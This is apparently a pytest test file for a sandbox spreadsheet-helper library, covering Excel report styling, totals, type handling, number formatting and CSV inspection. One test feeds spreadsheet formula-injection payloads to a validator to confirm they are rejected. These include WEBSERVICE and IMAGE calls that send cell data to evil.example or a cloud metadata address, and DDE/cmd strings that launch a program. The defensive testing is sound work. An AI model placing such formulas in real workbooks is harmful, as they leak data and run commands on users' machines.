"""Tests for the pre-installed sandbox `conclave_helpers` library."""

from __future__ import annotations

from pathlib import Path

import openpyxl
import pytest
from sandbox_mcp.sandbox_helpers import cells, csv_files, excel_report, number_text


def test_excel_report_builds_styled_workbook_with_formulas_and_injection_guard(tmp_path: Path) -> None:
    out = tmp_path / "model.xlsx"
    rep = excel_report.ExcelReport("Q4 Credit Summary", subtitle="Test Book")
    ws = rep.add_sheet("Summary")
    rep.add_kpis(ws, [("Total Debt", 420.5, "$M"), ("Leverage", 4.1, "x")])
    hdr, end = rep.add_table(
        ws,
        [
            {"Facility": "Term Loan B", "Current": 300.0, "Stress": 325.0, "Variance": None},
            {"Facility": '=HYPERLINK("http://evil")', "Current": 120.5, "Stress": 135.0, "Variance": None},
        ],
        formats={"Current": "$M", "Stress": "$M", "Variance": "$M"},
        formulas={"Variance": "=C{r}-B{r}"},
        total_row=True,
    )
    rep.add_note(ws, "Source: credit_agreement.pdf")
    rep.save(str(out))

    assert out.is_file()
    wb = openpyxl.load_workbook(out, data_only=False)
    s = wb["Summary"]
    assert s.views.sheetView[0].showGridLines is False
    bad_cell = s.cell(row=hdr + 2, column=1)
    assert bad_cell.data_type == "s"
    assert bad_cell.quotePrefix is True
    assert bad_cell.value == '=HYPERLINK("http://evil")'
    assert s.cell(row=hdr + 1, column=4).value == f"=C{hdr + 1}-B{hdr + 1}"
    assert s.cell(row=end, column=1).value == "Total"
    assert s.cell(row=end, column=2).value == f"=SUM(B{hdr + 1}:B{end - 1})"
    assert s.cell(row=end, column=4).value == f"=SUM(D{hdr + 1}:D{end - 1})"


def test_excel_report_total_row_sums_products_and_recomputes_ratios(tmp_path: Path) -> None:
    """H1 regression: multiplicative formula column (=B{r}*C{r}) must SUM on total row, while % ratio recomputes."""
    out = tmp_path / "totals.xlsx"
    rep = excel_report.ExcelReport("Book")
    ws = rep.add_sheet("P/L")
    assert rep._ws("P/L") is ws
    hdr, end = rep.add_table(
        ws,
        {"Item": ["A", "B"], "Qty": [10, 20], "Price": [5, 7], "MV": [None, None], "Share": [None, None]},
        formats={"Qty": "int", "Price": "$2", "MV": "$0", "Share": "%"},
        formulas={"MV": "=B{r}*C{r}", "Share": "=D{r}/190"},
        total_row=True,
    )
    rep.save(str(out))
    wb = openpyxl.load_workbook(out, data_only=False)
    assert wb.sheetnames == ["P L"]
    s = wb["P L"]
    assert s.cell(row=end, column=4).value == f"=SUM(D{hdr + 1}:D{end - 1})"
    assert s.cell(row=end, column=5).value == f"=D{end}/190"


def test_excel_report_handles_clean_dash_plus_na_datetime64_period_ctrl_and_groupby_index(
    tmp_path: Path,
) -> None:
    from datetime import UTC, datetime

    import numpy as np
    import pandas as pd

    out = tmp_path / "edge_types.xlsx"
    rep = excel_report.ExcelReport("Edge Types")
    ws = rep.add_sheet("Data")
    hdr, _ = rep.add_table(
        ws,
        [
            {
                "Note": "-\x00\x0bclean",
                "Delta": "+5.2% vs plan",
                "Missing": pd.NA,
                "When": datetime(2026, 12, 25, 12, 0, tzinfo=UTC),
                "NpDate": np.datetime64("2026-12-26T00:00:00", "ns"),
                "Quarter": pd.Period("2026Q4", freq="Q"),
                "Tags": ["a", "b"],
            },
        ],
    )
    gdf = pd.DataFrame({"Sector": ["Tech", "Health"], "Rev": [100, 200]}).groupby("Sector").sum()
    ghdr, gend = rep.add_table(ws, gdf, formulas={"Prev": "=B{r-1}"})
    rep.save(str(out))
    wb = openpyxl.load_workbook(out, data_only=False)
    s = wb["Data"]
    assert s.cell(row=hdr + 1, column=1).value == "-clean"
    assert s.cell(row=hdr + 1, column=2).value == "+5.2% vs plan"
    assert s.cell(row=hdr + 1, column=3).value is None
    assert s.cell(row=hdr + 1, column=4).value == datetime(2026, 12, 25, 12, 0)
    assert s.cell(row=hdr + 1, column=5).value == datetime(2026, 12, 26, 0, 0)
    assert s.cell(row=hdr + 1, column=6).value == "2026Q4"
    assert s.cell(row=hdr + 1, column=7).value == '["a", "b"]'
    assert s.cell(row=ghdr, column=1).value == "Sector"
    assert s.cell(row=gend, column=1).value in ("Health", "Tech")


def test_formula_wrapper_rejects_unsafe_and_allows_quoted_display_text() -> None:
    assert cells.Formula("SUM(A1:A5)").expr == "=SUM(A1:A5)"
    assert cells.Formula('=IF(A1>0,"Margin call (est.)","")').expr == '=IF(A1>0,"Margin call (est.)","")'
    assert cells.Formula("='Margin Call (Q4)'!B2").expr == "='Margin Call (Q4)'!B2"
    assert cells.Formula("='A|B'!A1").expr == "='A|B'!A1"
    assert cells.Formula("=SUM(Table1[Amount])").expr == "=SUM(Table1[Amount])"
    for bad in (
        '=WEBSERVICE("http://169.254.169.254")',
        "='a\"b'!A1&WEBSERVICE(\"http://evil.example/\"&A1)&'c\"d'!A1",
        "=cmd|' /C calc'!A0",
        "=cmd|'/C calc\n'!A0",
        '=DDE("cmd","/C calc","!")',
        '=IMAGE("http://evil.example/leak?x="&A1)',
        "='[secret.xlsx]Sheet1'!A1",
        "='C:\\x\\book.xlsx'!Name",
        '=CUBEVALUE("conn","[Measures].[x]")',
        '=STOCKHISTORY("AAPL",DATE(2026,1,1))',
    ):
        with pytest.raises(ValueError, match="Unsafe Excel formula"):
            cells.Formula(bad)


def test_pct_and_currency_formatting_is_consistent() -> None:
    assert number_text._fmt_num(0.1, "%") == "10.0%"
    assert number_text._fmt_num(1.8, "%") == "180.0%"
    assert number_text._fmt_num(1.2, "%pts") == "1.2%"
    assert number_text._fmt_num(1.2, "%", pct_fraction=False) == "1.2%"
    assert number_text._fmt_num(-150.0, "$M") == "-$150.0M"
    assert number_text._fmt_num(-12.5, "$2") == "-$12.50"


def test_write_excel_and_inspect_files_roundtrip(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    xlsx = tmp_path / "book.xlsx"
    excel_report.write_excel(
        str(xlsx),
        {
            "Positions": {
                "data": [{"Name": "Northwind", "Debt": 185.0}, {"Name": "Meridian", "Debt": 95.0}],
                "formats": {"Debt": "$M"},
                "total_row": True,
            }
        },
        title="Book",
    )
    res = csv_files.inspect_files(str(xlsx))
    captured = capsys.readouterr().out
    assert str(xlsx) in res
    assert "Positions" in captured
    assert "Northwind" in captured
    dup_csv = tmp_path / "dup.csv"
    dup_csv.write_text("A, A\n1,2\n", encoding="utf-8")
    dup_res = csv_files.inspect_files(str(dup_csv))
    assert dup_res[str(dup_csv)]["cols"] == ["A", "A_2"]
